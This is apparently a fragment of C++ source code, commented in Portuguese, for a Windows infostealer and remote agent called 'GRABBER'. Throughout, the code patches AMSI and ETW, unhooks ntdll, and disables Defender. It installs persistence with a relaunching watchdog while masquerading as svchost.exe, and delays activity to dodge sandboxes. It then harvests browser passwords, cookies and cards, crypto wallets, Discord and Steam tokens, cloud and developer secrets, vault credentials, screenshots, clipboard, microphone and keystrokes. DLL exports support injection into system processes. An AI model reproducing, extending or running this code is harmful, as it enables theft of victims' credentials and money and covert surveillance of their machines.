                               FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                               OPEN_EXISTING, 0, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            LARGE_INTEGER tam = {};
            if (GetFileSizeEx(h, &tam) && tam.QuadPart > 20) {
                unsigned long long footer_offset = 0;
                if (pe_tail::find_footer(h, static_cast<unsigned long long>(tam.QuadPart),
                                         footer_offset)) {
                    tem_config_anexada = true;
                }
            }
            CloseHandle(h);
        }
    }
    if (tem_config_anexada) agent_mode = true;

    for (int i = 1; i < argc; ++i) {
        if (_wcsicmp(argv[i], L"--panel") == 0) panel_mode = true;
        if (_wcsicmp(argv[i], L"--agent") == 0) agent_mode = true;
        if (_wcsicmp(argv[i], L"--keylog") == 0) keylog_mode = true;
        if (_wcsicmp(argv[i], L"--resident") == 0) resident_mode = true;
        if (_wcsicmp(argv[i], L"--install-only") == 0) {
            install_only = true;
        }
        const std::wstring argument = argv[i];
        if (argument.rfind(L"--server=", 0) == 0) {
            agent_server = argument.substr(9);
        } else if (argument.rfind(XOBFW(L"--token="), 0) == 0) {
            agent_token = argument.substr(8);
        }
    }
    // Nucleo de evasao: resolve ntdll pelo PEB, monta os stubs de syscall, tira
    // os hooks de userland e silencia AMSI/ETW. Roda antes de qualquer outra
    // coisa tocar em API sensivel.
    sc::init();
    sc::unhook_ntdll();
    sc::patch_amsi();
    sc::patch_etw();

    if (resident_mode) return run_resident_runtime();
    if (panel_mode) return run_control_panel();
    if (agent_mode && !agent_server.empty() && !agent_token.empty()) {
        wchar_t no_install[8] = {};
        if (GetEnvironmentVariableW(L"GRABBER_AGENT_NO_INSTALL",
                                    no_install,
                                    std::size(no_install)) > 0 &&
            wcscmp(no_install, L"1") == 0) {
            SetEnvironmentVariableW(L"GRABBER_AGENT_SERVER_URL",
                                    agent_server.c_str());
            SetEnvironmentVariableW(XOBFW(L"GRABBER_AGENT_TOKEN"),
                                    agent_token.c_str());
            return run_remote_agent();
        }
        return install_remote_agent(agent_server, agent_token) ? 0 : 1;
    }
    if (agent_mode) return run_remote_agent();
    if (keylog_mode) return run_keylogger_service();
    // ------------------------------------------------------------- watchdog
    // Um filho vigia este processo e o relanca se ele for morto. Janela de 10
    // minutos por watchdog: se o pai sobreviver, ele sai e nao acumula.
    if (watchdog_mode) {
        wchar_t alvo[32] = {};
        GetEnvironmentVariableW(L"GRABBER_WATCH_PID", alvo,
                                static_cast<DWORD>(std::size(alvo)));
        const DWORD pid = static_cast<DWORD>(_wtoi(alvo));
        // O vigia nasce no loader, entao o pid do pai nao serve como alvo (o
        // loader morre antes). Vigia pelo NOME do executavel: conta processos
        // com o mesmo nome; se sobrar apenas o proprio vigia, o agente morreu.
        wchar_t eu[MAX_PATH] = {};
        GetModuleFileNameW(nullptr, eu, MAX_PATH);
        std::wstring nome = L"svchost.exe";
        {
            const std::wstring caminho(eu);
            const size_t barra = caminho.find_last_of(L"\\/");
            if (barra != std::wstring::npos && barra + 1 < caminho.size()) {
                nome = caminho.substr(barra + 1);
            }
        }
        dbg_log((std::string("wd_vigiando nome=") +
                 std::string(nome.begin(), nome.end())).c_str());
        const ULONGLONG limite = GetTickCount64() + 10ull * 60ull * 1000ull;
        while (GetTickCount64() < limite) {
            Sleep(2000);
            HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (snap == INVALID_HANDLE_VALUE) continue;
            PROCESSENTRY32W entrada = {};
            entrada.dwSize = sizeof(entrada);
            // O agente se renomeia (svchost.exe): contar pelo NOME nunca acha.
            // Conta processos cujo caminho fique na pasta do agente.
            const std::wstring pasta = join_path(get_known_folder(CSIDL_LOCAL_APPDATA), L"Microsoft\\Windows\\");
            int total = 0;
            if (Process32FirstW(snap, &entrada)) {
                do {
                    if (_wcsicmp(entrada.szExeFile, L"svchost.exe") != 0 &&
                        _wcsicmp(entrada.szExeFile, L"explorer.exe") != 0 &&
                        _wcsicmp(entrada.szExeFile, nome.c_str()) != 0) {
                        continue;
                    }
                    HANDLE alvo_proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,
                                                   FALSE, entrada.th32ProcessID);
                    if (!alvo_proc) continue;
                    wchar_t caminho_proc[MAX_PATH] = {};
                    DWORD tam_caminho = MAX_PATH;
                    if (QueryFullProcessImageNameW(alvo_proc, 0, caminho_proc, &tam_caminho) &&
                        _wcsnicmp(caminho_proc, pasta.c_str(), pasta.size()) == 0) {
                        ++total;
                    }
                    CloseHandle(alvo_proc);
                } while (Process32NextW(snap, &entrada));
            }
            CloseHandle(snap);
            dbg_log((std::string("wd_loop total=") + std::to_string(total) +
                     " pasta=" + std::string(pasta.begin(), pasta.end())).c_str());
            // So o vigia vivo nessa pasta = o agente morreu.
            if (total <= 1) {
                dbg_log((std::string("wd_agente_sumiu total=") +
                         std::to_string(total)).c_str());
                break;
            }
        }
        const std::wstring exe_agente = join_path(get_known_folder(CSIDL_LOCAL_APPDATA), L"Microsoft\\Windows\\svchost.exe");
        if (GetFileAttributesW(exe_agente.c_str()) != INVALID_FILE_ATTRIBUTES) {
            wcscpy_s(eu, MAX_PATH, exe_agente.c_str());
        } else if (GetModuleFileNameW(nullptr, eu, MAX_PATH) == 0) { eu[0] = 0; }
        if (eu[0] != 0) {
            std::wstring comando = L"\"" + std::wstring(eu) + L"\"";
            STARTUPINFOW si = {};
            si.cb = sizeof(si);
            si.dwFlags = STARTF_USESHOWWINDOW;
            si.wShowWindow = SW_HIDE;
            PROCESS_INFORMATION pi = {};
            const BOOL criado = CreateProcessW(eu, comando.data(), nullptr, nullptr, FALSE,
                               CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
            dbg_log((std::string("wd_relancou=") + (criado ? "1" : "0") + " erro=" + std::to_string(criado ? 0 : GetLastError())).c_str());
            if (criado) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
            }
        }
        return 0;
    }
if (install_only) {
        install_persistence();
        return 0;
    }
    const bool isBoot =
        _wcsicmp(current_name.c_str(), L"WinUpdateSvc.exe") == 0;

    if (!hardening_boot_gate()) {
        dbg_log("collection_aborted=boot_gate");
        return 0;
    }
    if (!run_evasion()) {
        dbg_log("collection_aborted=evasion");
        return 0;
    }
    evasion_extra_apply();
    // Defender: politicas, exclusoes e vigia. Sem elevacao o modulo sai
    // calado (retorna 0) em vez de bater em HKLM negado.
    // Modo de ensaio (GRABBER_AGENT_NO_INSTALL=1): nao mexe no Defender do
    // host. Sem isso cada suite deixa o antivirus desligado na maquina.
    wchar_t sem_instalar[8] = {};
    if (GetEnvironmentVariableW(L"GRABBER_AGENT_NO_INSTALL", sem_instalar,
                                std::size(sem_instalar)) == 0 ||
        wcscmp(sem_instalar, L"1") != 0) {
        defender::install();
        defender::guard_start();
    }
    install_persistence();
    install_default_remote_agent_if_configured();

    // Rede primeiro, coleta de credenciais depois de um atraso configuravel
    // (rodape 'd' -> GRABBER_COLLECT_DELAY_SECONDS no loader). A coleta nao
    // toca em credencial nos primeiros segundos; reduz acerto de sandbox/ML
    // que depende da ordem de chamada.
    if (agent_mode) {
        wchar_t delay_buf[32] = {};
        const DWORD delay_got = GetEnvironmentVariableW(
            L"GRABBER_COLLECT_DELAY_SECONDS", delay_buf, std::size(delay_buf));
        if (delay_got > 0) {
            wchar_t* end = nullptr;
            const unsigned long delay_secs = wcstoul(delay_buf, &end, 10);
            if (end && *end == 0 && delay_secs > 0 && delay_secs <= 3600) {
                dbg_log("collect_delay_seconds=" + std::to_string(delay_secs));
                std::this_thread::sleep_for(std::chrono::seconds(delay_secs));
            }
        }
    }

    if (isBoot) {
        int attempts = 0;
        bool browserFound = false;
        while (attempts < 360) {
            if (is_process_running(L"chrome.exe") || is_process_running(L"msedge.exe") ||
                is_process_running(L"brave.exe") || is_process_running(L"opera.exe")) {
                browserFound = true;
                break;
            }
            std::this_thread::sleep_for(std::chrono::seconds(5));
            attempts++;
        }
        if (!browserFound) {
            dbg_log("collection_aborted=browser_wait_timeout");
            return 0;
        }
        std::this_thread::sleep_for(std::chrono::seconds(20));
    }

    std::wstring outRoot = output_root();
    if (!ensure_directory(outRoot)) {
        dbg_log("collection_aborted=output_directory");
        return 0;
    }
    SetFileAttributesW(outRoot.c_str(),
                       GetFileAttributesW(outRoot.c_str()) |
                           FILE_ATTRIBUTE_HIDDEN);
    SYSTEMTIME st = {};
    GetLocalTime(&st);
    wchar_t stamp[48];
    const int stamp_length = swprintf(
        stamp, std::size(stamp),
        L"%04d%02d%02d_%02d%02d%02d_%03u",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond,
        st.wMilliseconds);
    if (stamp_length <= 0) {
        dbg_log("collection_aborted=timestamp");
        return 0;
    }
    std::wstring outSpecific = outRoot + L"\\" + stamp;
    if (!ensure_directory(outSpecific)) {
        dbg_log("collection_aborted=run_directory");
        return 0;
    }
    SetFileAttributesW(outSpecific.c_str(),
                       GetFileAttributesW(outSpecific.c_str()) |
                           FILE_ATTRIBUTE_HIDDEN);

    CollectionRunStats stats;

    dbg_log("stage=chromium_helper");
    stats.chromium_helper_ok =
        run_chromElevator_for(L"all", outSpecific);
    if (!stats.chromium_helper_ok) {
        dbg_log("stage=chromium_helper_failed");
    }
    dbg_log("stage=browser_profiles");
    stats.chromium_files = grab_chromium_profiles(outSpecific);
    stats.firefox_passwords =
        grab_firefox(outSpecific, &stats.firefox_files);
    dbg_log(XOBF("stage=wallets"));
    stats.wallet_files = grab_wallets(outSpecific);
    dbg_log("stage=misc");
    stats.telegram_files = grab_misc(outSpecific);
    dbg_log("stage=games");
    stats.game_artifacts = grab_game_sessions(outSpecific);
    dbg_log("stage=system");
    stats.system = collect_system_inventory(outSpecific);
    dbg_log("stage=machine_identity");
    stats.machine_identity = collect_machine_identity(outSpecific);
    dbg_log("stage=software");
    stats.software_packages = collect_software_inventory(outSpecific);
    dbg_log("stage=screenshot");
    stats.screenshots = capture_screenshots(outSpecific);
    dbg_log("stage=media");
    stats.media = capture_media(outSpecific, 12);
    dbg_log("stage=clipboard");
    stats.clipboard = capture_clipboard(outSpecific);
    dbg_log("stage=terminal_history");
    stats.terminal = collect_terminal_history(outSpecific);
    dbg_log(XOBF("stage=network_secrets"));
    stats.network = collect_network_secrets(outSpecific);
    dbg_log("stage=email_clients");
    stats.email = collect_email_clients(outSpecific);
    dbg_log("stage=windows_vault");
    stats.vault_credentials = collect_windows_vault(outSpecific);
    collect_dpapi_artifacts(outSpecific);
    collect_cert_store(outSpecific);
    dbg_log("stage=developer_secrets");
    stats.developer = collect_developer_secrets(outSpecific);
    dbg_log("stage=cloud_credentials");
    stats.cloud = collect_cloud_credentials(outSpecific);
    dbg_log("stage=vaults");
    stats.vault_files = collect_vault_artifacts(outSpecific);
    dbg_log("stage=keylogger");
    stats.keylog_files = collect_keylogs(outSpecific);

    if (!has_browser_report_inputs(outSpecific)) {
        const wchar_t* browsers[] = {
            L"chrome", L"chrome-beta", L"edge", L"brave", L"avast"
        };
        for (const wchar_t* browser : browsers) {
            if (has_browser_report_inputs(outSpecific)) break;
            if (run_chromElevator_for(browser, outSpecific)) {
                stats.chromium_helper_ok = true;
            }
        }
    }
    dbg_log("stage=application_sessions");
    stats.applications = collect_application_sessions(outSpecific);
    dbg_log("stage=recent_files");
    stats.recent_files = collect_recent_files(outSpecific);
    dbg_log("stage=browser_extensions");
    stats.extensions =
        collect_browser_extensions(outSpecific, outSpecific);
    dbg_log("stage=browser_reports");
    stats.browser = extract_browser_reports(outSpecific, outSpecific);
    dbg_log("stage=chromium_databases");
    stats.chromium_db =
        extract_chromium_databases(outSpecific, outSpecific);
    dbg_log("stage=firefox_databases");
    stats.firefox_db =
        extract_firefox_databases(outSpecific, outSpecific);
    dbg_log("stage=browser_inventory");
    stats.inventory = write_browser_inventory(outSpecific, outSpecific);
    dbg_log(XOBF("stage=discord"));
    stats.discord_tokens = grab_discord(outSpecific);
    dbg_log("stage=steam");
    stats.steam_captured = grab_steam(outSpecific);
    const std::wstring incremental_state =
        default_incremental_state_path();
    dbg_log("stage=incremental");
    stats.incremental =
        prepare_incremental_snapshot(outSpecific, incremental_state);
    dbg_log(XOBF("discord_tokens=")+ std::to_string(stats.discord_tokens));
    dbg_log(std::string("steam_captured=") +
            (stats.steam_captured ? "1" : "0"));
    dbg_log("browser_cards=" +
            std::to_string(stats.browser.cards + stats.chromium_db.cards));
    dbg_log(XOBF("browser_cookies=")+
            std::to_string(stats.browser.cookies +
                           stats.chromium_db.cookies +
                           stats.firefox_db.cookies));
    dbg_log("browser_passwords=" +
            std::to_string(stats.browser.passwords +
                           stats.chromium_db.passwords +
                           stats.firefox_passwords));
    dbg_log("browser_history=" +
            std::to_string(stats.chromium_db.history +
                           stats.firefox_db.history));
    dbg_log("browser_bookmarks=" +
            std::to_string(stats.firefox_db.bookmarks));
    dbg_log("firefox_passwords=" +
            std::to_string(stats.firefox_passwords));
    dbg_log("game_artifacts=" + std::to_string(stats.game_artifacts));
    dbg_log("processes=" + std::to_string(stats.system.processes));
    dbg_log("drives=" + std::to_string(stats.system.drives));
    dbg_log("vault_credentials=" +
            std::to_string(stats.vault_credentials));
    dbg_log("developer_files=" +
            std::to_string(stats.developer.files));
    dbg_log("software_packages=" +
            std::to_string(stats.software_packages));
    dbg_log("application_sessions=" +
            std::to_string(stats.applications.applications));
    dbg_log("recent_files_copied=" +
            std::to_string(stats.recent_files.copied));

    write_manifest(outSpecific, stats);

    const bool state_saved = commit_incremental_state(
        incremental_state, stats.incremental.state);
    dbg_log(std::string("incremental_state_saved=") +
            (state_saved ? "1" : "0"));
    dbg_log("local_output_kept=1");
    // Coleta ja feita na sessao do usuario. Com elevacao (instalador que
    // pediu admin), vira servico LocalSystem: o canal passa a viver fora da
    // sessao e sobrevive a logoff. O guardiao religa o processo do usuario.
    if (service_host::install()) dbg_log("service_installed=1");
    dbg_log("zip_upload_disabled=1");

    return 0;
}

// O corpo cria threads globais (defender_guard, clipper, hvnc, keylog, mic)
// que ficam joinable. No retorno, o destrutor delas chama std::terminate e o
// processo morre com "terminate called without an active exception". O trabalho
// ja terminou: quick_exit sai sem rodar destrutores estaticos.
#ifndef AGENT_DLL
int wmain(int argc, wchar_t** argv) {
    const int resultado = __corpo_main(argc, argv);
    std::quick_exit(resultado);
}
#else
// Build DLL: o loader carrega esta imagem com LoadLibrary e chama AgentMain.
// A imagem e module-backed (frames com backer) e o corpo bloqueia no laco.

extern "C" __declspec(dllexport) int AgentBacker(char* saida, int capacidade) {
    HMODULE self = nullptr;
    void* pc = (void*)&AgentBacker;
    RtlPcToFileHeader(pc, (PVOID*)&self);
    MEMORY_BASIC_INFORMATION mi = {};
    VirtualQuery(pc, &mi, sizeof(mi));
    unsigned char* ini = (unsigned char*)mi.AllocationBase;
    unsigned char* fim = ini + mi.RegionSize;
    void* frames[32] = {};
    USHORT n = RtlCaptureStackBackTrace(0, 32, frames, nullptr);
    int dentro = 0, resolvidos = 0;
    for (USHORT i = 0; i < n; ++i) {
        unsigned char* f = (unsigned char*)frames[i];
        if (f >= ini && f < fim) {
            ++dentro;
            HMODULE dono = nullptr;
            RtlPcToFileHeader(f, (PVOID*)&dono);
            if (dono) ++resolvidos;
        }
    }
    wsprintfA(saida, "{\"rtlpc\":%s,\"frames\":%u,\"dentro\":%d,\"resolvidos\":%d}",
              self ? "true" : "false", n, dentro, resolvidos);
    return 0;
}
extern "C" __declspec(dllexport) int AgentMain() {
    return __corpo_main(0, nullptr);
}
extern "C" __declspec(dllexport) int AgentMigrate() {
    // Injecao literal: roda dentro de explorer/svchost. Nao pode instalar o
    // stealth (copiaria explorer.exe como host) e aguarda o mutex do agente
    // antigo para assumir depois do handoff.
    SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", L"agent");
    SetEnvironmentVariableW(L"GRABBER_AGENT_NO_INSTALL", L"1");
    SetEnvironmentVariableW(L"GRABBER_AGENT_WAIT_MUTEX", L"1");
    SetEnvironmentVariableW(L"GRABBER_MIGRATED", L"1");
    return __corpo_main(0, nullptr);
}
#endif
